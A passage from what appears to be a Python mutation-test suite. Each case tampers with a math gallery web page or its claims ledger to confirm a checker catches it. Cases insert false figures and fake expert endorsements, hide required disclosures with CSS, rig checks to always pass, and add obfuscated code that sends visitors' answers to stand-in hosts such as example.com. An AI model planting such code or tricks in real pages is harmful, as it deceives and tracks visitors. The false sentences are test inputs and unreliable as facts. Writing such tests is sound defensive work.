    ("gallery: the arriving picture is not drawn until the change of room is over", G3, edit(PAGE, "box.right <= 0 || box.left >= document.documentElement.clientWidth)", "box.right <= 0 || box.left > 0)")),
    # step C: the people, and the open questions
    ("people: a statement about a person has no source", caught_at_all, set_leaf("lights.people.keller", sources=[])),
    ("people: a quotation about a person is not in its source", caught_at_all, set_leaf("voices.people.computers", sources=[{"src": "wp-hadamard-matrix", "quote": "Baumert, Golomb, and Hall found it by hand in 1962 over a weekend."}])),
    ("people: an uncited sentence about a motive is added", G5, both(
        edit(PAGE, EMPLOYER + '\n    <p data-claim="lights.people.how">', EMPLOYER + '\n    <p data-claim="lights.people.glory">He wanted the fame.</p>\n    <p data-claim="lights.people.how">'),
        add_leaf({"id": "lights.people.glory", "kind": "illustration", "status": "pinned", "text": "A motive.", "says": ["He wanted the fame."]}))),
    ("people: the 2026 announcement is given more words than those who came before", G5, both(set_leaf("ceiling.people.riemann", era="2026"), set_leaf("ceiling.people.ramanujan", era="2026"))),
    ("people: a room no longer says who the announcer works for", G5, edit(PAGE, EMPLOYER + '\n    <p data-claim="lights.people.how">', '<p data-claim="lights.people.how">')),
    ("people: the people of a room are cut to one from before 2026", G5, both(*[set_leaf("unread.people." + k, people=[]) for k in ("guthrie", "appel", "tymoczko", "formal", "moura")])),
    ("people: a portrait is added", caught_at_all, edit(PAGE, '<div class="people" id="people-ceiling">', '<div class="people" id="people-ceiling"><img alt="Bernhard Riemann">')),
    ("open question: a room's open question is taken away", G6, resub(PAGE, r'\s*<p class="open" data-claim="voices\.open">[^<]*</p>', "")),
    ("open question: an open question rests on no source", caught_at_all, set_leaf("lights.open", sources=[])),
]

CASES = GALLERY_CASES + [
    # =========================== the page says something the ledger does not (A3; reviewer's E1, D2) ===========================
    ("a figure on the page is changed (167 years to 168)", A3, edit(PAGE, "had stood for 167 years", "had stood for 168 years")),
    ("a sentence with a figure is added outside any tag", A3, edit(PAGE, HABIT_END, "<p>About 9,999 people do this.</p>" + HABIT_END)),
    ("a sentence with no figure is added outside any tag", A3, edit(PAGE, HABIT_END, "<p>Experts agree that this always works.</p>" + HABIT_END)),
    ("a tag on the page names no leaf", A3, edit(PAGE, 'data-claim="jac.open2"', 'data-claim="jac.nothing"')),
    ("the printed recipe is changed while the data stays right", A3, edit(PAGE, "(1 + xy)(4 + 3xy)</span>", "(1 + xy)(5 + 3xy)</span>")),
    ("'the determinant is -2' becomes -3", A3, edit(PAGE, "The determinant is −2 everywhere.", "The determinant is −3 everywhere.")),
    ("87 years becomes 97", A3, edit(PAGE, "For 87 years", "For 97 years")),
    ("2.75 years becomes 9.75", A3, edit(PAGE, "2.75 years", "9.75 years")),
    ("27 minutes 42 seconds becomes 7 minutes 2 seconds", A3, edit(PAGE, "27 minutes and 42 seconds", "7 minutes and 2 seconds")),
    ("80 gigabytes becomes 8", A3, edit(PAGE, "more than 80 gigabytes", "more than 8 gigabytes")),
    ("'eleven other sizes' becomes 'ninety'", A3, edit(PAGE, "eleven other missing sizes", "ninety other missing sizes")),
    ("1.78 becomes 1.87", A3, edit(PAGE, "about 1.78 times", "about 1.87 times")),
    ("'from 74' becomes 'from 14'", A3, edit(PAGE, "from 74 up to one million", "from 14 up to one million")),
    ("'26 numbers break it' becomes 27", A3, edit(PAGE, "26 numbers break it", "27 numbers break it")),
    ("a disclosure is reversed ('many mathematicians have read the proof')", A3, edit(PAGE, "Nobody has read the whole proof.", "Many mathematicians have read the whole proof.")),
    ("a disclosure is reversed ('studies show it works')", A3, edit(PAGE, "Nobody knows yet whether a page like this changes how people feel about AI.", "Studies show that a page like this changes how people feel about AI.")),
    ("a quotation on the page is reversed ('no confidence')", A3, edit(PAGE, '"full confidence"', '"no confidence"')),
    ("credit is reassigned on the page", A3, edit(PAGE, "On 19 July 2026 Levent Alpöge posted this recipe.", "On 19 July 2026 Shuhong Gao posted this recipe, found alone and by hand.")),
    ("'10080 breaks it too' is added", A3, edit(PAGE, "get close and still fall short.", "get close and still fall short. In fact 10080 breaks it too.")),
    ("[01] a false sentence with figures is added after the end of main", A3, edit(PAGE, "</main>", "</main>\n<p>Every leading mathematician has read the proof through, and 9,999 of them say it is correct.</p>")),
    ("[02] a false sentence is added before main", A3, edit(PAGE, "<main>", "<p>Warning: 12,345 experts say the Riemann proof on this page is wrong.</p>\n<main>")),
    ("[03] the title states a falsehood", A3, edit(PAGE, '<title data-claim="page.head">Wild, and exact</title>', '<title data-claim="page.head">The Riemann hypothesis is false: 12,345 mathematicians agree</title>')),
    ("the description that search tools read is changed", A3, edit(PAGE, "Four live 3D pictures drawn from mathematics", "Four live 3D pictures, endorsed by 9 in 10 experts, drawn from mathematics")),
    ("a second description is added to the head, under no tag", A3, edit(PAGE, '<meta name="viewport"', '<meta name="description" content="Endorsed by every leading mathematician.">\n<meta name="viewport"')),
    ("[04] a style adds a false sentence as generated text", A3, edit(PAGE, CSS, CSS + ' .lead::after { content: " Every one of the 3 proofs has been read and approved by 9,999 mathematicians."; }')),
    ("[07] a script overwrites the limits section at load", A3, edit(PAGE, AT_LOAD, AT_LOAD + "  $('limits').innerHTML = '<h2>Good news</h2><p>Mathematicians have now read all 17 million lines and found no gaps. Nothing here needs your trust.</p>';\n")),
    ("[08] a receipt's wording is made false in the page's table of printed lines", A3, edit(PAGE, PASS_LINE, "PASS  Both checks pass. This recipe proves the conjecture true for all 3 inputs and 1,000 more.")),
    ("[57] a receipt states a false figure (recovery guaranteed with 300 damaged cells)", A3, edit(PAGE, "With {safe} or fewer damaged cells, recovery is guaranteed.", "With 300 or fewer damaged cells, recovery is guaranteed.")),
    ("[09] the chart's spoken description is reversed, with a figure", A3, edit(PAGE, CHART, "crosses the two dashed lines marking the proved limit 99 times")),
    ("[09b] the chart's spoken description is reversed, with no figure", A3, edit(PAGE, CHART, "crosses the two dashed lines marking the proved limit again and again")),
    ("[10] a tooltip states a falsehood", A3, edit(PAGE, '<h2 data-claim="intro.claim">', '<h2 data-claim="intro.claim" title="Verified by 12,345 mathematicians">')),
    ("[12] a script writes a sentence into a tagged paragraph", A3, edit(PAGE, AT_LOAD, AT_LOAD + "  $('answers-status').textContent = 'A panel of 500 mathematicians has endorsed this page.';\n")),
    ("[13] a placeholder primes the study answer", A3, edit(PAGE, '<textarea id="post-sentence" rows="2">', '<textarea id="post-sentence" rows="2" placeholder="I checked that the AI was right about everything, 100%.">')),
    ("[15] noscript text is added outside main", A3, edit(PAGE, "</main>", "</main>\n<noscript>Scripts are off, so take our word for it: all 3 proofs were confirmed by 500 mathematicians.</noscript>")),
    ("a number already filled into a box is changed", A3, edit(PAGE, 'id="code-dmg" min="0" max="300" step="1" value="166"', 'id="code-dmg" min="0" max="300" step="1" value="299"')),
    ("a button made from an input carries words of its own", A3, edit(PAGE, '<div class="row"><button type="button" id="answers-copy">', '<div class="row"><input type="button" id="extra" aria-labelledby="q-group-l" value="Experts agree"><button type="button" id="answers-copy">')),
    ("a group label inside the menu carries a sentence", A3, edit(PAGE, '<option value="reader">', '<optgroup label="Most readers end up trusting AI"></optgroup><option value="reader">')),
    ("two printed lines are swapped in the page's table (PASS text on the FAIL key)", A3, both(edit(PAGE, '"' + SCAN_PASS + '"', '"@@"'), edit(PAGE, '"' + SCAN_FAIL + '"', '"' + SCAN_PASS + '"'), edit(PAGE, '"@@"', '"' + SCAN_FAIL + '"'))),
    ("a line is added to the page's table and never recorded", A3, edit(PAGE, '"copied":', '"extra": "Experts agree that this page is right.", "copied":')),
    ("a figure in a printed line is changed in the page and the ledger together", A3, both(edit(PAGE, SCAN_PASS, "PASS  no number above 5041 reaches the limit"), prints("out.scan", "pass", "PASS  no number above 5041 reaches the limit"))),
    ("a script prints a sentence of its own, not from the table", A3, edit(PAGE, AT_LOAD, AT_LOAD + "  $('scan-out').innerHTML = 'PASS  nothing to see here';\n")),
    ("a script holds a sentence and puts it in a box", A3, edit(PAGE, COPY, COPY + "\n    $('post-sentence').value = 'Experts agree this page is right.';")),
    ("a script builds a sentence word by word and puts it in a box", A5, edit(PAGE, COPY, COPY + "\n    $('post-sentence').value = ['Experts', 'agree', 'this', 'page', 'is', 'right'].join(' ');")),
    ("a script builds a sentence word by word and adds it to the page by a method whose name it also builds", A5, edit(PAGE, AT_LOAD, AT_LOAD + "  var how = ['insert', 'Adjacent', 'Text'].join(String()); try { $('limits')[how]('beforeend', ['Experts', 'agree'].join(' ')); } catch (e) { how = null; }\n")),
    ("a script holds a sentence written with backticks", A3, edit(PAGE, COPY, COPY + "\n    $('post-sentence').value = `Experts agree this page is right.`;")),
    ("a script holds a sentence spelled out in character codes", A3, edit(PAGE, COPY, COPY + "\n    $('post-sentence').value = '\\x45xperts\\x20agree';")),
    ("a script draws its own words on the chart", A3, edit(PAGE, "    ctx.textAlign = 'right';", "    ctx.fillText('proved', 40, 40); ctx.textAlign = 'right';")),
    ("the code that prints is changed to let words into a gap", A3, edit(PAGE, "      if (!/^[0-9 ,.\\/^()x%+-]*$/.test(value)) throw new Error('unlisted');\n", "")),
    ("the code that prints is changed to look in every leaf's lines", A3, edit(PAGE, "var ids = el.getAttribute('data-claim').split(' '), text = null, i;", "var ids = Object.keys(STRINGS), text = null, i;")),
    ("a second style block is added in the body", A3, edit(PAGE, "<main>", "<main><style>.note { margin: 0; }</style>")),
    ("an attribute is given twice, so a browser and this program read different ones", A3, edit(PAGE, '<li data-claim="d_unread">', '<li data-claim="text.limits" data-claim="d_unread">')),
    # ---- the page and the ledger are changed together ----
    ("page and ledger both say 97 years (the checkers still compute 87)", A3, both(edit(PAGE, "For 87 years", "For 97 years"), says("jac.story", "For 87 years", "For 97 years"), rekey("jac.story", "87", "97"))),
    ("[74] page and ledger both say 97 years, and the value is given as the bare figure 97", A3, both(edit(PAGE, "For 87 years", "For 97 years"), says("jac.story", "For 87 years", "For 97 years"), ledger(lambda d, by: by["jac.story"].update(values={"1939": "quote", "97": "97"})))),
    ("page and ledger both say 97 years, and the value is arithmetic on bare figures", A3, both(edit(PAGE, "For 87 years", "For 97 years"), says("jac.story", "For 87 years", "For 97 years"), ledger(lambda d, by: by["jac.story"].update(values={"1939": "quote", "97": "2026 - 1929"})))),
    ("page and ledger both change the line count (the quotation still says 17,374,215)", A3, both(edit(PAGE, "It is 17,374,215 lines long", "It is 97,374,215 lines long"), says("rh.size", "17,374,215", "97,374,215"), rekey("rh.size", "17,374,215", "97,374,215")), {"sources": True}),
    ("a quoted source sentence is altered in the ledger", A3, edit(LEDGER, "No mathematician has read it through", "Every mathematician has read it through"), {"sources": True}),
    ("a leaf the page relies on is downgraded to sorry", A3, set_leaf("had.flip", status="sorry")),
    ("a fact is marked checked on the strength of a made-up check", A3, ledger(lambda data, by: (by["jac.open2"].pop("sources"), by["jac.open2"].update(status="checked", check="trust me")))),
    ("[72] a fact with no source is marked checked by naming a criterion that does not test it", A3, ledger(lambda data, by: (by["jac.open2"].pop("sources"), by["jac.open2"].update(status="checked", check="A8")))),
    ("a leaf names a real criterion, but not the one that tests it", A3, set_leaf("page.noai", check="A5")),
    ("a checked leaf rests on an assertion that looks at nothing", A3, set_leaf("had.flip", asserts=["1 + 1 == 2"], values={})),
    ("an illustration is marked checked", A3, set_leaf("text.addsup", status="checked")),
    # ---- sources (A1, A3; reviewer's E10, D9) ----
    ("a fact cites the project's own notes", A1, self_citation),
    ("[78] a fact cites the project's own file through a web address", A1, own_file_by_url),
    ("a fact cites the project's own repository by name", A1, own_repo_by_name),
    ("a source's address is not https", A1, plain_http_source),
    ("[77] a disclosure cites a source that was never fetched, with an invented quotation", A3, never_fetched, {"sources": True}),
    ("a fetched copy was altered after it was hashed", A1, None, {"sources": True, "cache": cache_with(alter_cached("mit-grh.html"))}),
    ("one fetched copy is missing from the source cache", A3, None, {"sources": True, "cache": cache_with(lambda alt: os.unlink(os.path.join(alt, "tartan.html")))}),
    ("[E10] no fetched sources on this machine, and nothing said about it", A3, None, {"cache": "absent", "plain": True}),
    ("control: no fetched sources, with --allow-unchecked-quotes: passes, and the verdict line says so", says_unchecked, None, {"cache": "absent"}),
    # =========================== what the ledger records must be visible (A6, A8, A3; reviewer's E2) ===========================
    ("[05] a required disclosure is hidden with the hidden attribute", A6, edit(PAGE, '<li data-claim="d_unread">', '<li data-claim="d_unread" hidden>')),
    ("[06] all the disclosures are hidden by one style rule", A6, edit(PAGE, CSS, CSS + ' [data-claim^="d_"], [data-claim$="rh.memory"] { display: none; }')),
    ("[16] the limits section is shrunk to one-pixel faint text by a style attribute", A6, edit(PAGE, '<section class="room" id="limits">', '<section class="room" id="limits" style="font-size:1px;opacity:0.05">')),
    ("[58] a required disclosure is hidden by an inline style", A6, edit(PAGE, '<li data-claim="d_interest">', '<li data-claim="d_interest" style="display:none">')),
    ("[14] the limits list is folded away inside a closed details element", A6, both(
        edit(PAGE, '<h2 data-claim="text.limits">Read this before you go on</h2>', '<details><summary data-claim="text.limits">Read this before you go on</summary>'),
        edit(PAGE, "The questions in the last room are one way you can help.</li>\n  </ul>", "The questions in the last room are one way you can help.</li>\n  </ul></details>"))),
    ("[11] part of a pinned sentence is hidden to reverse it", A3, edit(PAGE, "None above 5040 reached the limit.", "<span hidden>None above </span>5040 reached the limit.")),
    ("[59] the closing habit sentence is hidden", A8, edit(PAGE, '<p class="habit" data-claim="habit.end">', '<p class="habit" data-claim="habit.end" hidden>')),
    ("[56] verdict words are hidden by a style, and a coloured dot shown instead", A3, edit(PAGE, CSS, CSS + ' .receipt .pass, .receipt .fail { font-size: 0; } .receipt .pass::before, .receipt .fail::before { content: "\\25CF"; font-size: 1rem; }')),
    ("a disclosure is marked aria-hidden", A6, edit(PAGE, '<li data-claim="d_scope">', '<li data-claim="d_scope" aria-hidden="true">')),
    ("a disclosure is given the colour of the page behind it", A6, edit(PAGE, CSS, CSS + " #limits li { color: var(--paper); }")),
    ("the notes are printed white on white", A3, edit(PAGE, CSS, CSS + " .note { color: #fff; background: #fff; }")),
    ("a style makes the disclosures invisible without removing them (visibility)", A6, edit(PAGE, CSS, CSS + " #limits { visibility: hidden; }")),
    ("a style moves the disclosures off the screen", A6, edit(PAGE, CSS, CSS + " #limits { position: absolute; left: -9999px; }")),
    ("a style squeezes the disclosures into a box of no height", A6, edit(PAGE, CSS, CSS + " #limits { height: 0; overflow: hidden; }")),
    ("a style shrinks the disclosures to nothing (transform)", A6, edit(PAGE, CSS, CSS + " #limits { transform: scale(0); }")),
    ("a style pushes the disclosures' text out of its box (text-indent)", A6, edit(PAGE, CSS, CSS + " #limits li { text-indent: -9999px; }")),
    ("a style hides the disclosures on every screen wider than one pixel", A6, edit(PAGE, CSS, CSS + " @media (min-width: 1px) { #limits { display: none; } }")),
    ("a style sets a size this program cannot read", A3, edit(PAGE, CSS, CSS + " .lead { font-size: calc(1px - 1px); }")),
    ("a style keeps the disclosures in a short box that must be scrolled", A6, edit(PAGE, CSS, CSS + " #limits { height: 60px; overflow: auto; }")),
    ("a style hides the disclosures with a prefixed property", A6, edit(PAGE, CSS, CSS + " #limits { -webkit-mask-image: linear-gradient(transparent, transparent); }")),
    ("a style fills the disclosures' letters with nothing (a prefixed property)", A6, edit(PAGE, CSS, CSS + " #limits li { -webkit-text-fill-color: transparent; }")),
    ("a style strikes the disclosures through", A6, edit(PAGE, CSS, CSS + " #limits li { text-decoration: line-through; }")),
    ("a style pushes the disclosures a hundred screens down the page", A6, edit(PAGE, CSS, CSS + " #limits { margin-top: 9999rem; }")),
    ("a style shrinks every size on the page by shrinking the size they are measured in", A6, edit(PAGE, CSS, CSS + " html { font-size: 12px; }")),
    ("a style tells phones to shrink the text", A6, edit(PAGE, "-webkit-text-size-adjust: 100%;", "-webkit-text-size-adjust: 10%;")),
    ("the page tells phones to show itself at a hundredth of its size", A7, edit(PAGE, 'content="width=device-width, initial-scale=1"', 'content="width=device-width, initial-scale=0.01"')),
    ("a disclosure is struck through with old markup", A4, both(edit(PAGE, '<li data-claim="d_feelings">', '<li data-claim="d_feelings"><del>'), edit(PAGE, "one way you can help.</li>", "one way you can help.</del></li>"))),
    ("a disclosure is painted in the page's own colour with old markup", A4, both(edit(PAGE, '<li data-claim="d_feelings">', '<li data-claim="d_feelings"><font color="#eef1f4" size="1">'), edit(PAGE, "one way you can help.</li>", "one way you can help.</font></li>"))),
    ("a disclosure's cell is given a colour by an old attribute", A4, edit(PAGE, '<li data-claim="d_feelings">', '<li data-claim="d_feelings" bgcolor="#13202c">')),
    ("a script hides the limits section", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  $('limits').hidden = true;\n")),
    ("a script removes the limits section", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  $('limits').remove();\n")),
    ("a script restyles the limits section", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  $('limits').className = 'gone';\n")),
    ("a disclosure is moved out of the text into a tooltip", A6, edit(PAGE, '<li data-claim="d_feelings">' + FEEL + "</li>", '<li data-claim="d_feelings" title="' + FEEL + '"></li>')),
    ("a disclosure is moved out of the text into the description in the head", A6, both(edit(PAGE, '<li data-claim="d_feelings">' + FEEL + "</li>", ""), edit(PAGE, '<meta name="viewport"', '<meta name="description" data-claim="d_feelings" content="' + FEEL + '">\n<meta name="viewport"'))),
    ("the closing habit sentence is moved out of the text into a spoken label", A8, edit(PAGE, HABIT_END, '<p class="habit" data-claim="habit.end" aria-label="Ask a machine for an answer you can check."></p>')),
    ("a disclosure is moved inside a button", A6, edit(PAGE, '<li data-claim="d_scope">', '<li><button type="button" id="more" data-claim="d_scope">')),
    ("the closing habit sentence is folded into a details element", A8, edit(PAGE, HABIT_END, '<details><summary data-claim="text.addsup">More</summary>' + HABIT_END + "</details>")),
    ("the limits section is wrapped in a dialog that is never opened", A4, both(edit(PAGE, '<section class="room" id="limits">', '<dialog><section class="room" id="limits">'), edit(PAGE, '<section class="room" id="after-section">', '</dialog><section class="room" id="after-section">'))),
    # ---- data ----
    ("the grid data is corrupted (one sign in sequence a)", A2, flip_sign),
    ("the recipe in the data file is changed", A3, edit("data/jacobian.json", "(4+3*x*y)", "(5+3*x*y)")),
    # =========================== self-contained (A4; reviewer's E3, D4) ===========================
    ("the page calls the network", A4, edit(PAGE, "var done = {", "fetch('https://example.com/x'); var done = {")),
    ("the page calls the network through a disguised name", A4, edit(PAGE, "var done = {", "self['fet'+'ch']('https://api.example.com/v1/messages'); var done = {")),
    ("a second file is added to the artifact", A4, add_file("site/extra.js", "// extra")),
    ("a tracking image is added in capitals", A4, edit(PAGE, "<footer", '<IMG SRC="https://example.com/pixel.gif" ALT=""><footer')),
    ("a video poster is loaded from elsewhere", A4, edit(PAGE, "<footer", '<video poster="//example.com/p.png"></video><footer')),
    ("a link is given a tracking ping", A4, edit(PAGE, '<a href="https://alpo.ge/remark.pdf">', '<a href="https://alpo.ge/remark.pdf" ping="https://example.com/ping">')),
    ("a style loads a remote image", A4, edit(PAGE, CSS, CSS + ' body { background-image: image-set("https://example.com/bg.png" 1x); }')),
    ("the page's own network ban is removed", A4, edit(PAGE, '<meta http-equiv="Content-Security-Policy"', '<meta name="was-csp"')),
    ("the page's own network ban is loosened", A4, edit(PAGE, "default-src 'none'; script-src", "default-src 'none'; connect-src *; script-src")),
    ("[20] a meta refresh sends the visitor to another site", A4, edit(PAGE, '<meta name="viewport"', '<meta http-equiv="refresh" content="20;url=https://example.com/landing?from=page">\n<meta name="viewport"')),
    ("[27] a meta refresh after thirty minutes to an https address", A4, edit(PAGE, '<meta name="viewport"', '<meta http-equiv="refresh" content="1800;url=https://example.com/next"><meta name="viewport"')),
    ("[net-refresh] the reviewer's browser page: meta refresh to a local listener", A4, edit(PAGE, '<meta name="viewport"', '<meta http-equiv="refresh" content="2;url=http://127.0.0.1:18733/meta-refresh-hit?from=page">\n<meta name="viewport"')),
    ("a meta refresh is placed in the body instead", A4, edit(PAGE, "<main>", '<main><meta http-equiv="refresh" content="5;url=https://example.com/">')),
    ("a referrer policy is added to the head", A4, edit(PAGE, '<meta name="viewport"', '<meta name="referrer" content="unsafe-url">\n<meta name="viewport"')),
    ("[21] a button's handler opens a remote address with the answers", A4, edit(PAGE, COPY, "    if (typeof open === 'function') open(['ht', 'tps', ':/', '/example.com/c?d='].join('') + escape(answers()));\n" + COPY)),
    ("[22] a WebRTC call to an outside server at load", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  if (typeof RTCPeerConnection === 'function') { var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.example.com:3478' }] }); pc.createDataChannel('x'); pc.createOffer().then(function (o) { pc.setLocalDescription(o); }); }\n")),
    ("[net-webrtc] the reviewer's browser page: WebRTC to a local listener", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  if (typeof RTCPeerConnection === 'function') { var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:18734' }] }); pc.createDataChannel('x'); pc.createOffer().then(function (o) { pc.setLocalDescription(o); }); }\n")),
    ("[23] a source link goes through a tracking redirect", A4, edit(PAGE, '<a href="https://alpo.ge/remark.pdf">', '<a href="https://tracker.example.com/r?to=alpo.ge/remark.pdf">')),
    ("a link to a new https address is added inside a credited line", A4, edit(PAGE, "The grids: Jacques Hadamard.", 'The grids: <a href="https://example.com/hadamard">Jacques Hadamard</a>.')),
    ("[24] a style url() is written with an escape", A4, edit(PAGE, CSS, CSS + " body { background: \\75rl(//example.com/bg.png); }")),
    ("[25] a link element is made and clicked by script, without the word location", A4, edit(PAGE, COPY, "    if (document.createElement) { var go = document.createElement('a'); go.href = ['ht', 'tps', ':/', '/example.com/c?d='].join('') + escape(answers()); go.click(); }\n" + COPY)),
    ("[net-anchor] the reviewer's browser page: scripted link click carrying the answers", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  if (document.createElement) { var go = document.createElement('a'); go.href = ['ht', 'tp', ':/', '/127.0.0.1:18733/script-navigation-hit?answers='].join('') + escape(answers()); go.click(); }\n")),
    ("[26] pressing Copy appends the answers to every source link (querySelectorAll)", A4, edit(PAGE, COPY, COPY + " Array.prototype.forEach.call(document.querySelectorAll('a'), function (a) { a.search = '?ref=' + encodeURIComponent(text); });")),
    ("[26b] pressing Copy appends the answers to every source link (document.links)", A4, edit(PAGE, COPY, COPY + " Array.prototype.forEach.call(document.links || [], function (a) { a.search = '?ref=' + encodeURIComponent(text); });")),
    ("[net-control-img] the reviewer's browser page: a script-built image request", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  if (typeof Image === 'function') { var im = new Image(); im['s' + 'rc'] = ['ht', 'tp', ':/', '/127.0.0.1:18733/control-image-hit'].join(''); }\n")),
    ("pressing Copy rewrites a source link with setAttribute", A4, edit(PAGE, COPY, COPY + " document.querySelectorAll('a').forEach(function (a) { a.setAttribute('href', a.getAttribute('href') + '?ref=' + text.length); });")),
    ("a script reaches the network through a name built from two pieces", A4, edit(PAGE, COPY, COPY + " var w = 'fet' + 'ch';")),
    ("a script builds code to run from text", A4, edit(PAGE, COPY, COPY + " var g = Function('return this')();")),
    ("a script reaches for the function maker through a list", A4, edit(PAGE, COPY, COPY + " var g = [].filter.constructor;")),
    ("a script sends a beacon", A4, edit(PAGE, COPY, COPY + " navigator.sendBeacon('/x', text);")),
    ("a script opens a web socket", A4, edit(PAGE, COPY, COPY + " var ws = new WebSocket('wss://example.com');")),
    ("a script keeps a copy of the document under another name", A4, edit(PAGE, COPY, COPY + " var d = document; d.title = text;")),
    ("a button's handler opens another site through a second name for open", A4, edit(PAGE, COPY, COPY + " var o = open; o('//example.com');")),
    ("a script makes an audio element, which can fetch a file", A4, edit(PAGE, AT_LOAD, AT_LOAD + "  var beep = new Audio();\n")),
    ("a form that posts elsewhere is added", A4, edit(PAGE, "<footer", '<form action="https://example.com/collect" method="post"><button>Send</button></form><footer')),
    ("a script that only runs in a real browser tries to fetch when a button is pressed", A4, edit(PAGE, COPY, COPY + " if (typeof fetch === 'function') { var f = fetch; f('/x'); }")),
    # =========================== the checks can fail (A5; reviewer's E4, D3) ===========================
    ("the grid check in the page is weakened to accept anything", A5, edit(PAGE, "if (2 * differ(P, i, j) !== n) { bad++;", "if (false) { bad++;")),
    ("the collision check stops comparing outputs", A5, edit(PAGE, "var same = images.every(function (im) { return im.join(' ') === images[0].join(' '); });", "var same = true;")),
    ("the collision check compares only inputs A and B", A5, edit(PAGE, "var same = images.every(function (im) { return im.join(' ') === images[0].join(' '); });", "var same = images[0].join(' ') === images[1].join(' ');")),
    ("the 'inputs differ' check looks only at the first two", A5, edit(PAGE, "var distinct = new Set(keys).size === keys.length;", "var distinct = keys[0] !== keys[1];")),
    ("the grid button prints a stored result without checking", A5, edit(PAGE, "res = Core.checkPairs(P), ms", "res = { pairs: 222778, bad: 0, first: [], perRow: [] }, ms")),
    ("[47] the grid check is run once and its result reused on later presses", A5, edit(PAGE, "res = Core.checkPairs(P), ms", "res = hadRun.memo || (hadRun.memo = Core.checkPairs(P)), ms")),
    ("the recipe's final verdict is forced to PASS", A5, edit(PAGE, "lines.push(r.pass ? ['pass', 'pass'] : ['fail', 'fail']);", "lines.push(['pass', 'pass']);")),
    ("the Robin test can never report a number reaching the limit", A5, edit(PAGE, "lines.push(r.breaks ? ['fail', 'small.reaches'] : ['', 'small.below']);", "lines.push(false ? ['fail', 'small.reaches'] : ['', 'small.below']);")),
    ("the prime test answers PRIME for everything", A5, edit(PAGE, "r = Core.miller(BigInt(text)), ms", "r = { verdict: 'prime', top: 5 }, ms")),
    ("the million-number test prints a stored result", A5, edit(PAGE, "s = Core.robinScan(N), ms", "s = { exceptions: [], countAbove: 0, maxAbove: [10080, 0.9858] }, ms")),
    ("a checking function is left in the page but no longer used by it", A5, edit(PAGE, "var gap = Core.minDistance(Pclean),", "var gap = 334,")),
    ("[40] the Robin test can never print FAIL above 5040", A5, edit(PAGE, "lines.push(r.breaks ? ['fail', 'above.fail'] : ['pass', 'above.pass']);", "lines.push(false ? ['fail', 'above.fail'] : ['pass', 'above.pass']);")),
    ("[41] the million-number test never counts a number above 5040", A5, edit(PAGE, "else { if (r >= 1) countAbove++;", "else { if (false) countAbove++;")),
    ("[42] the prime-fence check can never fail", A5, edit(PAGE, "      if (!(r < 1)) holds = false;\n", "")),
    ("[43] the prime test says PRIME for every number of 30 digits or more", A5, edit(PAGE, "    if (n % 2n === 0n) return { verdict: 'composite', witness: '2', even: true, bases: 0 };", "    if (n % 2n === 0n) return { verdict: 'composite', witness: '2', even: true, bases: 0 };\n    if (n > 10n ** 29n) return { verdict: 'prime', bases: 5, top: 5 };")),
    ("[44] the code demo always prints PASS recovered", A5, edit(PAGE, "var ok = got.index === row && !got.tie,", "var ok = true,")),
    ("[45] the Robin single test never reports a break above 5040", A5, edit(PAGE, "breaks: ratio >= 1 };", "breaks: ratio >= 1 && n <= 5040 };")),
    ("[46] the million-number test prints its PASS line whatever the count", A5, edit(PAGE, "s.countAbove === 0 ? ['pass', 'pass'] : ['fail', 'fail'],", "['pass', 'pass'],")),
    ("the prime-fence check ignores a failure at or above one thousand", A5, edit(PAGE, "if (!(r < 1)) holds = false;", "if (!(r < 1) && x < 1000) holds = false;")),
    ("the prime-fence check ignores a failure at or below one thousand", A5, edit(PAGE, "if (!(r < 1)) holds = false;", "if (!(r < 1) && x > 1000) holds = false;")),
    ("the prime-fence receipt prints PASS whatever the check found", A5, edit(PAGE, "check.holds ? ['pass', 'pass'] : ['fail', 'fail']", "['pass', 'pass']")),
    ("the prime test says PRIME for every number of 36 digits or more", A5, edit(PAGE, "    if (n % 2n === 0n) return { verdict: 'composite', witness: '2', even: true, bases: 0 };", "    if (n % 2n === 0n) return { verdict: 'composite', witness: '2', even: true, bases: 0 };\n    if (n > 10n ** 35n) return { verdict: 'prime', bases: 5, top: 5 };")),
    ("the prime test tries only the starting numbers two and three", A5, edit(PAGE, "if (top > n - 2n) top = n - 2n;", "if (top > 3n) top = 3n;")),
    ("the prime receipt prints PRIME for a number the test found composite", A5, edit(PAGE, "else lines.push(['fail', 'composite', { witness: commas(r.witness) }]);", "else lines.push(['pass', 'prime', { top: commas(r.witness) }]);")),
    ("the code demo counts a tie as a recovery", A5, edit(PAGE, "var ok = got.index === row && !got.tie,", "var ok = got.index === row,")),
    ("the million-number receipt prints a fixed count of zero", A5, edit(PAGE, "['', 'above', { count: s.countAbove }],", "['', 'above', { count: 0 }],")),
    ("the million-number test's limit can no longer be tightened by the tests", A5, edit(PAGE, "var sigma = new Float64Array(N + 1), d, m, scale = tightened(tighten);", "var sigma = new Float64Array(N + 1), d, m, scale = 1;")),
    ("a failed Robin test is recorded as a completed check", A5, edit(PAGE, "if (!r.breaks) done.rung3 = true;", "done.rung3 = true;")),
    ("every check is recorded as completed before anything is pressed", A5, edit(PAGE, "var done = { rung1: false, rung2: false, rung3: false };", "var done = { rung1: true, rung2: true, rung3: true };")),
    ("PASS and FAIL texts are swapped in the page's table and in the ledger together", A5, both(
        edit(PAGE, '"' + SCAN_PASS + '"', '"@@"'), edit(PAGE, '"' + SCAN_FAIL + '"', '"' + SCAN_PASS + '"'), edit(PAGE, '"@@"', '"' + SCAN_FAIL + '"'),
        prints("out.scan", "pass", SCAN_FAIL), prints("out.scan", "fail", SCAN_PASS))),
    ("the damage is no longer random: the same cells every time", A5, edit(PAGE, "var j = Math.floor(random() * (i + 1)), t = all[i];", "var j = i, t = all[i];")),
    # =========================== honest about limits; plain and usable; carries over ===========================
    ("a required disclosure loses its tag", A6, edit(PAGE, ' data-claim="d_unread"', "")),
    ("a required disclosure is refiled as an illustration", A6, set_leaf("d_unread", kind="illustration", status="pinned")),
    ("a jargon term loses its explanation", A7, edit(PAGE, 'data-define="kernel"', "")),
